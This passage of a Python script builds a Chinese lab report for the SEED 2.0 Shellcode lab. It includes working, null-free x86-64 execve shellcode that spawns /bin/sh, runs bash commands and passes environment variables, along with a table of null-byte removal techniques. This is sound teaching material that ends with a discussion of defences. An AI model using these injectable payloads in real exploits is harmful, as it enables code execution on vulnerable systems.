              "等 pop rbx 拿到字符串地址后，再用 mov byte [rbx+7], al 把第 8 个字节改成 0x00。"
              "因为此时 rax 已经被 xor rax, rax 清零，所以 al 就是 0。这条 mov 的机器码是 "
              "88 43 07，同样不含 0 字节。")

    heading(doc, "3.3.4  执行复杂命令（Task 2.c）", level=3)
    body(doc, "本任务要求用 execve 执行 /bin/bash -c \"echo hello; ls -la\"，因此 argv 需要 4 个元素。"
              "数据区按以下布局组织（rbx 指向字符串 \"/bin/bash\" 的首字节）：")
    table(doc, ["偏移", "内容", "长度", "用途"], [
        ["0 – 9", "/bin/bash + 0xFF", "10", "argv[0] 指向的字符串"],
        ["10 – 12", "-c + 0xFF", "3", "argv[1] 指向的字符串"],
        ["13 – 31", "echo hello; ls -la + 0xFF", "19", "argv[2] 指向的命令串"],
        ["32 – 63", "argv[0..3]", "32", "4×8 字节的指针数组"],
    ], widths=[2.6, 6.4, 2.0, 4.4])
    caption(doc, "表 6  复杂命令的数据区布局")
    body(doc, "代码在拿到 rbx 后，先把三处 0xFF 改成 0x00，再依次写入 4 个指针：")
    code_block(doc, """section .text
  global _start
_start:
    jmp short two
one:
    pop rbx
    xor rax, rax
    mov byte [rbx+9], al        ; "/bin/bash" 的 0xFF -> 0
    mov byte [rbx+12], al       ; "-c" 的 0xFF -> 0
    mov byte [rbx+31], al       ; 命令串的 0xFF -> 0
    mov [rbx+32], rbx           ; argv[0] = &"/bin/bash"
    lea rax, [rbx+10]
    mov [rbx+40], rax           ; argv[1] = &"-c"
    lea rax, [rbx+13]
    mov [rbx+48], rax           ; argv[2] = &命令串
    xor rax, rax
    mov [rbx+56], rax           ; argv[3] = 0
    mov rdi, rbx
    lea rsi, [rbx+32]
    xor rdx, rdx
    mov al, 59
    syscall
two:
    call one
    db '/bin/bash', 0xFF
    db '-c', 0xFF
    db 'echo hello; ls -la', 0xFF
    times 32 db 0xAA""")
    body(doc, "运行后先输出 hello，随后列出当前目录，说明命令确实被 bash 执行；机器码 125 字节，"
              "不含 0 字节。")
    figure(doc, "task2/2c-01-run.png", "图 14  执行 /bin/bash -c \"echo hello; ls -la\" 的结果")
    figure(doc, "task2/2c-02-zerocheck.png", "图 15  复杂命令版本：125 字节，0 个零字节")

    heading(doc, "3.3.5  传递环境变量（Task 2.d）", level=3)
    body(doc, "execve 的第三个参数是环境变量数组 envp。本任务执行 /usr/bin/env，"
              "并传入三个环境变量，需要把 argv 与 envp 都构造出来：")
    table(doc, ["偏移", "内容", "长度"], [
        ["0 – 12", "/usr/bin/env + 0xFF", "13"],
        ["13 – 22", "aaa=hello + 0xFF", "10"],
        ["23 – 32", "bbb=world + 0xFF", "10"],
        ["33 – 48", "ccc=hello world + 0xFF", "16"],
        ["49 – 64", "argv[] = {&env 字符串, 0}", "16"],
        ["65 – 96", "envp[] = {&aaa=hello, &bbb=world, &ccc=hello world, 0}", "32"],
    ], widths=[2.6, 10.4, 2.4])
    caption(doc, "表 7  myenv64 的数据区布局")
    code_block(doc, """section .text
  global _start
_start:
    jmp short two
one:
    pop rbx
    xor rax, rax
    mov byte [rbx+12], al       ; "/usr/bin/env" 结尾 0xFF -> 0
    mov byte [rbx+22], al       ; "aaa=hello" 结尾
    mov byte [rbx+32], al       ; "bbb=world" 结尾
    mov byte [rbx+48], al       ; "ccc=hello world" 结尾
    mov [rbx+49], rbx           ; argv[0]
    mov [rbx+57], rax           ; argv[1] = 0
    lea rax, [rbx+13]
    mov [rbx+65], rax           ; env[0] = &"aaa=hello"
    lea rax, [rbx+23]
    mov [rbx+73], rax           ; env[1] = &"bbb=world"
    lea rax, [rbx+33]
    mov [rbx+81], rax           ; env[2] = &"ccc=hello world"
    xor rax, rax
    mov [rbx+89], rax           ; env[3] = 0
    mov rdi, rbx
    lea rsi, [rbx+49]
    lea rdx, [rbx+65]           ; rdx = &envp[0]
    mov al, 59
    syscall
two:
    call one
    db '/usr/bin/env', 0xFF
    db 'aaa=hello', 0xFF
    db 'bbb=world', 0xFF
    db 'ccc=hello world', 0xFF
    times 48 db 0xAA""")
    body(doc, "运行结果按 envp 的顺序输出三个变量，说明 rdx 正确指向了环境变量数组；"
              "机器码 174 字节，不含 0 字节。")
    figure(doc, "task2/2d-01-run.png", "图 16  /usr/bin/env 输出三个环境变量")
    figure(doc, "task2/2d-02-zerocheck.png", "图 17  环境变量版本：174 字节，0 个零字节")


def build_task3(doc):
    heading(doc, "3.4  Task 3：编写 Shellcode（方法二）", level=2)
    heading(doc, "3.4.1  方法二原理", level=3)
    body(doc, "方法二不再把数据放在代码段，而是用 push 把字符串与指针数组动态构造在栈上，"
              "再用 rsp 取址。官方示例 another_sh64.s 如下：")
    code_block(doc, """section .text
global _start
_start:
    xor  rdx, rdx       ; rdx = 0
    push rdx            ; 压入字符串结尾的 0
    mov  rax, '/bin//sh'
    push rax            ; 压入字符串（8 字节正好一条 mov）
    mov  rdi, rsp       ; rdi = 字符串地址
    push rdx            ; argv[1] = 0
    push rdi            ; argv[0] = 字符串地址
    mov  rsi, rsp       ; rsi = argv 数组地址
    xor  rax, rax
    mov  al, 59         ; execve
    syscall""")
    body(doc, "这段代码的机器码为 30 字节且不含 0 字节：字符串用一条 mov rax, '/bin//sh' 取得"
              "（8 字节常量中没有零），结尾的 0 由 push rdx 单独压入，argv 数组则用两次 push 构造。"
              "由于所有数据都在栈上，程序执行时不需要写代码段，因此用普通的 ld 链接即可。")
    heading(doc, "3.4.2  用方法二实现同一条复杂命令（Task 3.a）", level=3)
    body(doc, "要把这条命令搬到方法二上，需要在栈上依次压入三个字符串，再压入 4 个指针。"
              "由于 push 只能压 8 字节块，字符串要切成 8 字节的小块从高位往低位压，"
              "结尾的 0 与填充字节用「先把 rax 清零、再用 mov ax 写入两个字符」的方式拼出，"
              "这样机器码里就不会出现 0 字节。栈布局如下：")
    table(doc, ["地址", "内容"], [
        ["rsp + 0 … +23", "echo hello; ls -la + 结尾 0 + 5 字节填充"],
        ["rsp + 24 … +31", "-c + 结尾 0 + 5 字节填充"],
        ["rsp + 32 … +47", "/bin/bash + 结尾 0 + 6 字节填充"],
        ["rsp 以下", "argv[] = {&/bin/bash, &-c, &命令串, 0}"],
    ], widths=[4.4, 11.0])
    caption(doc, "表 8  方法二的栈布局")
    code_block(doc, """section .text
  global _start
_start:
    xor rdx, rdx                 ; rdx = 0
    ; ---- 压入 "/bin/bash" ----
    xor rax, rax
    mov al, 'h'                  ; rax = 0x68 = 'h' + 7 个 0
    push rax
    mov rax, 0x7361622f6e69622f  ; "/bin/bas"
    push rax
    ; ---- 压入 "-c" ----
    xor rax, rax
    mov ax, 0x632d               ; "-c"
    push rax
    ; ---- 压入 "echo hello; ls -la"（从高到低三块） ----
    xor rax, rax
    mov ax, 0x616c               ; "la"
    push rax
    mov rax, 0x2d20736c203b6f6c  ; "lo; ls -"
    push rax
    mov rax, 0x6c6568206f686365  ; "echo hel"
    push rax
    ; ---- 构造 argv 并调用 execve ----
    mov rbx, rsp                 ; rbx = &命令串
    push rdx                     ; argv[3] = 0
    push rbx                     ; argv[2] = &命令串
    lea rax, [rbx+24]
    push rax                     ; argv[1] = &"-c"
    lea rax, [rbx+32]
    push rax                     ; argv[0] = &"/bin/bash"
    mov rsi, rsp                 ; rsi = &argv[0]
    mov rdi, rax                 ; rdi = &"/bin/bash"
    xor rdx, rdx                 ; rdx = 0
    xor rax, rax
    mov al, 59
    syscall""")
    body(doc, "运行结果与方法一相同（先 hello，再列目录），但机器码只有 89 字节，"
              "比方法一的 125 字节少 36 字节，且不需要 --omagic。")
    figure(doc, "task3/3a-01-run.png", "图 18  方法二执行 /bin/bash -c \"echo hello; ls -la\"")
    figure(doc, "task3/3a-02-zerocheck.png", "图 19  方法二版本：89 字节，0 个零字节")
    heading(doc, "3.4.3  两种方法对比（Task 3.b）", level=3)
    table(doc, ["对比维度", "方法一（call/pop）", "方法二（push/rsp）"], [
        ["数据存放位置", "代码段（call 之后的 db 区）", "栈（由 push 构造）"],
        ["取址方式", "call 压入返回地址，pop 取出", "直接用 rsp"],
        ["复杂命令的机器码长度", "125 字节", "89 字节"],
        ["是否需要代码段可写", "需要（要改 0xFF 与 argv 占位）", "不需要"],
        ["链接选项", "ld --omagic", "ld"],
        ["字符串是否需运行期修补", "需要（0xFF 改成 0x00）", "不需要（0 随 push 入栈）"],
        ["代码可读性", "数据混在代码段，反汇编会把字符串当指令", "数据与代码分离，较直观"],
        ["适用场景", "注入到可写代码段、需最小改动的场合", "注入到栈/堆等可写区域的通用场合"],
    ], widths=[3.6, 6.0, 6.0])
    caption(doc, "表 9  两种取址方法的对比")
    body(doc, "两种方法都能满足「位置无关」与「无 0 字节」两个要求，但各有取舍。方法一的优点是"
              "结构直观、所有字符串都摆在同一块连续区域里，便于按偏移计算 argv，"
              "缺点是必须写代码段（因此示例需要 --omagic）、字符串结尾要运行期修补，"
              "而且数据与代码混在一起容易被反汇编器误当成指令。方法二的优点是自包含、"
              "不需要写代码段、不需要修补字符串，机器码更短——同样是执行 "
              "/bin/bash -c \"echo hello; ls -la\"，方法二比方法一短 36 字节，"
              "这在缓冲区溢出的场景里意味着更大的成功率；缺点是需要手工把字符串切成 8 字节块"
              "并按逆序压栈，偏移量都要自己算，编写时容易出错。")
    body(doc, "就本实验而言，我更倾向方法二：它不依赖代码段可写、字节数更少，"
              "也更符合真实攻击中「shellcode 注入到栈或堆」的情形；"
              "代价是编写与调试的工作量更大，需要先用纸笔算清楚栈布局。")


def build_ch4_5(doc):
    heading(doc, "4  实验分析", level=1)
    heading(doc, "4.1  两种取址方法的本质区别", level=3)
    body(doc, "方法一与方法二解决的是同一个问题——如何在不写死地址的前提下拿到字符串与数组的地址，"
              "但它们的锚点不同。方法一以「代码段中 call 之后的返回地址」为锚点：call 天然会把"
              "下一条指令的地址压栈，而这个地址恰好落在数据区上，于是 pop 一下就得到了数据的"
              "位置，属于典型的「PC 相对」取址。方法二以「栈指针」为锚点：数据本身就由 push "
              "构造在栈上，rsp 就是数据区基址，属于「栈相对」取址。前者要求数据与代码在同一段、"
              "且该段可读可执行；后者只要求栈可写，与实际攻击场景（注入到栈或堆）更契合。")
    heading(doc, "4.2  消除 0 字节的手法汇总", level=3)
    body(doc, "实验中用到的去零手法可以归纳为下表。核心思路只有一句话：尽量不用「带 0 的立即数」"
              "与「以 0 结尾的数据」，或者让 0 在运行时再出现。")
    table(doc, ["手法", "示例", "适用场合", "代价"], [
        ["异或自清零", "xor rax, rax", "寄存器要置 0", "无，且比 mov 更短"],
        ["先清零再写低位", "xor rax,rax; mov al,59", "小立即数（系统调用号等）", "多一条指令"],
        ["改用更窄的寄存器", "mov edx,14 而非 mov rdx,14", "32 位以内的小常量", "需确认高 32 位无影响"],
        ["非零字节占位 + 运行期改 0", "db '/bin/sh',0xFF; mov [rbx+7],al", "字符串结尾、指针数组占位",
         "要求所在内存可写"],
        ["移位构造", "mov rax,0xFFFF...99; shl rax,56; shr rax,56", "需要 8 字节常量但含 0 时",
         "指令较多"],
        ["负位移/短跳转", "call 的 disp32 为 FF FF FF FF 类负值", "前后跳转", "无"],
    ], widths=[3.8, 5.8, 3.4, 2.6])
    caption(doc, "表 10  消除 0 字节的常用手法")
    body(doc, "对照来看，原始 mysh64 的 12 个 0 字节正好覆盖了其中的三类：寄存器置 0（8 个）、"
              "小立即数高位补零（3 个）、字符串结尾（1 个）。这也解释了为什么去零之后长度反而"
              "从 64 字节降到 60 字节：xor 比 mov 立即数短、mov al 比 mov rax 短，"
              "节省的长度抵消了新增的修补指令。")
    heading(doc, "4.3  体积与数据对比", level=3)
    table(doc, ["版本", "功能", "机器码长度", "0 字节数", "需要 --omagic"], [
        ["hello.s", "打印 Hello, world!", "39 B", "24", "否"],
        ["mysh64.s（原始）", "执行 /bin/sh", "64 B", "12", "是"],
        ["mysh64_z.s", "执行 /bin/sh", "60 B", "0", "是"],
        ["mysh_bash64.s", "/bin/bash -c \"…\"（方法一）", "125 B", "0", "是"],
        ["myenv64.s", "/usr/bin/env + 3 个环境变量", "174 B", "0", "是"],
        ["another_sh64.s", "执行 /bin/sh（方法二）", "30 B", "0", "否"],
        ["bash_sh64.s", "/bin/bash -c \"…\"（方法二）", "89 B", "0", "否"],
    ], widths=[3.6, 6.2, 2.4, 2.0, 2.4])
    caption(doc, "表 11  各版本机器码体积对比")
    body(doc, "数据呈现出两个规律：其一，功能越复杂，机器码越长——从 60 字节（单纯起 shell）"
              "到 125 字节（带 3 个字符串与 4 个指针）、174 字节（再加 4 个环境变量指针与 4 个字符串）；"
              "其二，同样功能下方法二明显更短（89 B 对 125 B、30 B 对 60 B），原因是被压入栈的"
              "常量只占代码里的 8 字节 mov 与 1 字节 push，而方法一要把整段字符串原样放进代码段，"
              "还要额外写指针。")
    heading(doc, "4.4  几个值得注意的观察", level=3)
    body(doc, "（1）反汇编器会把字符串当指令。由于方法一把数据放在 call 之后，objdump 顺序往下"
              "反汇编时会把这些 ASCII 字节解释成指令，输出里出现 (bad)、imul、jmp FWORD PTR 之类的"
              "奇怪指令（见图 9 中 0x28 之后的部分）。这不是数据被破坏，而是线性反汇编无法区分"
              "代码与数据的正常现象，也提醒我们：判断机器码是否含 0 字节应当看原始字节，"
              "而不是看反汇编结果。")
    body(doc, "（2）0xFF 占位法依赖「内存可写」。方法一在代码段里把 0xFF 改成 0x00，"
              "因此示例必须用 ld --omagic 让代码段可写；这也是手册特意提示 --omagic 的原因。"
              "一旦换成真实的注入场景（数据落在栈或堆），这个前提就自动满足了。")
    body(doc, "（3）objcopy 抽出的 .text 才是真正的 shellcode。可执行文件 hello 有 8888 字节，"
              "而它的 .text 只有 39 字节；后者不依赖 ELF 头、段表和符号表，可以原样写进字节数组"
              "注入执行。Task 1 中 mov rsi, msg 的立即数在目标文件里为 0、链接后才被填成 0x402000，"
              "也从反面说明：真正的 shellcode 必须能在运行时自己算地址。")
    body(doc, "（4）argv[0] 的语义。execve 要求 argv[0] 通常为程序本身的名字，"
              "本实验把字符串地址同时给了 rdi（filename）与 argv[0]，二者一致，"
              "因此 bash 能正常识别自己的 argv 并解析 -c 参数。若把 argv[0] 写成别的字符串，"
              "程序仍能启动，但命令名的显示与某些程序的行为会不同。")
    heading(doc, "4.5  安全启示", level=3)
    body(doc, "这个实验从一个侧面说明了为什么现代系统要同时启用多项防护。ASLR 让栈、堆、"
              "共享库地址随机化，硬编码地址的 shellcode 无法工作，因此需要本实验中的"
              "「运行时自取址」；而 NX（不可执行栈）让注入到栈上的代码无法执行，"
              "直接封死了方法二的经典用法；栈保护（canary）则会阻止覆盖返回地址进入 shellcode。"
              "这些机制叠加后，单纯的注入式攻击成本大幅提高，这也是理解攻击原理对于"
              "防御设计的价值所在。")

    heading(doc, "5  实验结论", level=1)
    body(doc, "本实验完整完成了 SEED Shellcode 开发实验的三个任务，主要结论如下。")
    body(doc, "第一，掌握了从汇编源码到可执行机器码的完整流程：nasm 汇编成可重定位目标文件、"
              "ld 链接成可执行文件、objdump 反汇编取机器码、objcopy 精确抽取 .text 段。"
              "实验测得 hello 的机器码只有 39 字节，而可执行文件有 8888 字节，"
              "说明 shellcode 与「程序」是两个层面的东西。")
    body(doc, "第二，验证了两种位置无关取址方法。方法一利用 call 压入的返回地址配合 pop 取得"
              "数据区地址，gdb 实测 rbx = 0x4000a8 指向 \"/bin/sh\"；方法二直接在栈上构造数据、"
              "用 rsp 取址。两者都不依赖绝对地址，因而在 ASLR 全开的系统上仍能工作。")
    body(doc, "第三，系统掌握了消除 0 字节的方法：用 xor 自清零代替 mov 0、用 mov al 只写低 8 位、"
              "用非零字节占位再运行期修改、用窄寄存器与负位移等。实测把 mysh64 的 12 个 0 字节"
              "全部消除，长度由 64 字节降到 60 字节，功能不变；复杂命令与环境变量版本也全部做到"
              "零字节（125 B、174 B，方法二为 89 B）。")
    body(doc, "第四，方法二在体积与写权限要求上都优于方法一（89 B 对 125 B，且无需代码段可写），"
              "但编写时要把字符串切成 8 字节块逆序压栈、手工计算偏移，出错概率更高。"
              "实际使用中应视注入位置选择：若是可写代码段，方法一更直观；若是栈/堆，方法二更合适。")
    body(doc, "通过本实验，对「机器码层面的程序」有了具体的认识：没有 libc、没有链接器、"
              "只有寄存器和系统调用，程序依然可以完成启动 shell、执行命令、传递环境变量等实际功能。"
              "同时也体会到安全防护机制（ASLR、NX、栈保护）的必要性。")


def build_appendix(doc):
    heading(doc, "附录 A  hello.s 源码清单", level=1)
    code_block(doc, """global _start

section .text

_start:
  mov rdi, 1        ; the standard output
  mov rsi, msg      ; address of the message
  mov rdx, 14       ; length of the message
  mov rax, 1        ; the number of the write() system call
  syscall           ; invoke write(1, msg, 14)

  mov rdi, 0
  mov rax, 60       ; the number for the exit() system call
  syscall           ; invoke exit(0)

section .rodata
  msg: db "Hello, world!", 10""", size=9)

    heading(doc, "附录 B  mysh64.s（官方示例，含 12 个 0 字节）", level=1)
    code_block(doc, MYSH64_RAW, size=9)

    heading(doc, "附录 C  mysh64_z.s（去零版，60 字节 / 0 个零字节）", level=1)
    code_block(doc, """section .text
  global _start
_start:
    jmp short two
one:
    pop rbx
    mov [rbx+8], rbx
    xor rax, rax                ; 代替 mov rax, 0x00
    mov [rbx+16], rax
    mov [rbx+7], al             ; 把字符串结尾的 0xFF 改成 0x00
    mov rdi, rbx
    lea rsi, [rbx+8]
    xor rdx, rdx                ; 代替 mov rdx, 0x00
    mov al, 59                  ; 代替 mov rax, 59
    syscall
two:
    call one
    db '/bin/sh', 0xFF
    db 'AAAAAAAA'
    db 'BBBBBBBB'""", size=9)

    heading(doc, "附录 D  mysh_bash64.s（复杂命令，125 字节 / 0 个零字节）", level=1)
    code_block(doc, """section .text
  global _start
_start:
    jmp short two
one:
    pop rbx
    xor rax, rax
    mov byte [rbx+9], al        ; "/bin/bash" 的 0xFF -> 0
    mov byte [rbx+12], al       ; "-c" 的 0xFF -> 0
    mov byte [rbx+31], al       ; 命令串的 0xFF -> 0
    mov [rbx+32], rbx           ; argv[0] = &"/bin/bash"
    lea rax, [rbx+10]
    mov [rbx+40], rax           ; argv[1] = &"-c"
    lea rax, [rbx+13]
    mov [rbx+48], rax           ; argv[2] = &命令串
    xor rax, rax
    mov [rbx+56], rax           ; argv[3] = 0
    mov rdi, rbx
    lea rsi, [rbx+32]
    xor rdx, rdx
    mov al, 59
    syscall
two:
    call one
    db '/bin/bash', 0xFF
    db '-c', 0xFF
    db 'echo hello; ls -la', 0xFF
    times 32 db 0xAA""", size=9)

    heading(doc, "附录 E  myenv64.s（环境变量，174 字节 / 0 个零字节）", level=1)
    code_block(doc, """section .text
  global _start
_start:
    jmp short two
one:
    pop rbx
    xor rax, rax
    mov byte [rbx+12], al       ; "/usr/bin/env" 结尾
    mov byte [rbx+22], al       ; "aaa=hello" 结尾
    mov byte [rbx+32], al       ; "bbb=world" 结尾
    mov byte [rbx+48], al       ; "ccc=hello world" 结尾
    mov [rbx+49], rbx           ; argv[0]
    mov [rbx+57], rax           ; argv[1] = 0
    lea rax, [rbx+13]
    mov [rbx+65], rax           ; env[0] = &"aaa=hello"
    lea rax, [rbx+23]
    mov [rbx+73], rax           ; env[1] = &"bbb=world"
    lea rax, [rbx+33]
    mov [rbx+81], rax           ; env[2] = &"ccc=hello world"
    xor rax, rax
    mov [rbx+89], rax           ; env[3] = 0
    mov rdi, rbx
    lea rsi, [rbx+49]
    lea rdx, [rbx+65]           ; rdx = &envp[0]
    mov al, 59
    syscall
two:
    call one
    db '/usr/bin/env', 0xFF
    db 'aaa=hello', 0xFF
    db 'bbb=world', 0xFF
    db 'ccc=hello world', 0xFF
    times 48 db 0xAA""", size=9)

    heading(doc, "附录 F  bash_sh64.s（方法二，89 字节 / 0 个零字节）", level=1)
    code_block(doc, """section .text
  global _start
_start:
    xor rdx, rdx                 ; rdx = 0
    ; ---- 压入 "/bin/bash" ----
    xor rax, rax
    mov al, 'h'
    push rax
    mov rax, 0x7361622f6e69622f  ; "/bin/bas"
    push rax
    ; ---- 压入 "-c" ----
    xor rax, rax
    mov ax, 0x632d               ; "-c"
    push rax
    ; ---- 压入 "echo hello; ls -la" ----
    xor rax, rax
    mov ax, 0x616c               ; "la"
    push rax
    mov rax, 0x2d20736c203b6f6c  ; "lo; ls -"
    push rax
    mov rax, 0x6c6568206f686365  ; "echo hel"
    push rax
    ; ---- 构造 argv 并调用 execve ----
    mov rbx, rsp
    push rdx                     ; argv[3] = 0
    push rbx                     ; argv[2] = &命令串
    lea rax, [rbx+24]
    push rax                     ; argv[1] = &"-c"
    lea rax, [rbx+32]
    push rax                     ; argv[0] = &"/bin/bash"
    mov rsi, rsp
    mov rdi, rax
    xor rdx, rdx
    xor rax, rax
    mov al, 59
    syscall""", size=9)


def main():
    os.makedirs(OUT_DIR, exist_ok=True)
    doc = Document()

    # 页面设置：A4，页边距 2.4 / 2.0
    sec = doc.sections[0]
    sec.page_width = Cm(21.0)
    sec.page_height = Cm(29.7)
    sec.top_margin = Cm(2.4)
    sec.bottom_margin = Cm(2.2)
    sec.left_margin = Cm(2.4)
    sec.right_margin = Cm(2.2)
    sec.header_distance = Cm(1.4)
    sec.footer_distance = Cm(1.2)

    # 正文默认字体
    style = doc.styles["Normal"]
    style.font.name = BODY_FONT_EN
    style.font.size = Pt(10.5)
    style.element.rPr.rFonts.set(qn("w:eastAsia"), BODY_FONT_CN)

    header_text(sec, "汇编语言期中作业 · SEED 2.0 Shellcode 开发实验")
    page_number_footer(sec)

    build_cover(doc)
    build_toc(doc)
    build_ch1(doc)
    build_ch2(doc)
    build_ch3(doc)
    build_ch4_5(doc)
    build_appendix(doc)

    core = doc.core_properties
    core.title = "SEED 2.0 Shellcode 开发实验 —— 汇编语言期中作业实验报告"
    core.author = "廖川缘"
    core.subject = "汇编语言期中作业"
    core.comments = "由 script/build_doc.py 生成"

    out = os.path.join(OUT_DIR, OUT_NAME)
    doc.save(out)
    print("saved:", out, os.path.getsize(out), "bytes")
    return out


if __name__ == "__main__":
    main()
